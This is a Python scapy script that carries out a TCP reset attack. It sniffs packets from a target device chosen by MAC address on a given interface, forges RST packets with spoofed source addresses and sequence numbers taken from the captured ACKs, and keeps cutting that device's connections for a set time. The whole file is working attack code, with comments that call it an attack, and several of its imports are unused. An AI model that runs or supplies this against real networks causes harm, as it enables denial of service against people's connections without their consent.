import ipaddress

from scapy.all import *
import ifaddr
import threading
import random
import time

from scapy.layers.dns import DNS, DNSRR
from scapy.layers.inet import TCP, IP
from scapy.layers.l2 import Ether
from scapy.layers.ntlm import MAC
from scapy.layers.tls import handshake
from scapy.layers.tls.handshake import TLSClientHello
from scapy.layers.tls.record import TLS

DEFAULT_WINDOW_SIZE = 2052
initial_time = 0  # FIRST TIME
counter = 0  # COUNT THE NUMBER OF CLIENT HELLO

device_mac = str(sys.argv[1])
iface = str(sys.argv[2])
reset_time = int(sys.argv[3])





# In order for this attack to work on Linux, we must
# use L3RawSocket, which under the hood sets up the socket
# to use the PF_INET "domain". This is required because of the
# way localhost works on Linux.
#
# See https://scapy.readthedocs.io/en/latest/troubleshooting.html#i-can-t-ping-127-0-0-1-scapy-does-not-work-with-127-0-0-1-or-on-the-loopback-interface for more details.
conf.L3socket = L3RawSocket


def log(msg, params={}):
    formatted_params = " ".join([f"{k}={v}" for k, v in params.items()])
    print(f"{msg} {formatted_params}")


def is_adapter_localhost(adapter, localhost_ip):
    return len([ip for ip in adapter.ips if ip.ip == localhost_ip]) > 0





def is_packet_tcp_client_to_server(victim_mac):
    # def is_packet_tcp_client_to_server(server_ip, server_port, client_ip):

    def f(p):
        global f
        if not p.haslayer(TCP):
            return False
        src_mac = p[Ether].src
        return src_mac == victim_mac

    return f


def send_reset(iface, seq_jitter=0, ignore_syn=True):
    """Set seq_jitter to be non-zero in order to prove to yourself that the
    sequence number of a RST segment does indeed need to be exactly equal
    to the last sequence number ACK-ed by the receiver"""

    def f(p):
        src_ip = p[IP].src
        src_port = p[TCP].sport
        dst_ip = p[IP].dst
        dst_port = p[TCP].dport
        seq = p[TCP].seq
        ack = p[TCP].ack
        flags = p[TCP].flags

        log(
            "Grabbed packet",
            {
                "src_ip": src_ip,
                "dst_ip": dst_ip,
                "src_port": src_port,
                "dst_port": dst_port,
                "seq": seq,
                "ack": ack,
            }
        )

        if "S" in flags and ignore_syn:
            print("Packet has SYN flag, not sending RST")
            return

        # Don't allow a -ve seq
        jitter = random.randint(max(-seq_jitter, -seq), seq_jitter)
        if jitter == 0:
            print("jitter == 0, this RST packet should close the connection")

        rst_seq = ack + jitter
        p = IP(src=dst_ip, dst=src_ip) / TCP(sport=dst_port, dport=src_port, flags="R", window=DEFAULT_WINDOW_SIZE,
                                             seq=rst_seq)

        log(
            "Sending RST packet...",
            {
                "orig_ack": ack,
                "jitter": jitter,
                "seq": rst_seq,
            },
        )

        send(p, verbose=0, iface=iface)

    return f


def log_packet(p):
    """This prints a big pile of debug information. We could make a prettier
    log function if we wanted."""
    return p.show()


def run_tcp_reset():
    t = sniff(
        iface=iface,
        count=0,
        prn=send_reset(iface),
        lfilter=is_packet_tcp_client_to_server(device_mac),
        timeout=reset_time,
        )
    

if __name__ == "__main__":
    run_tcp_reset()

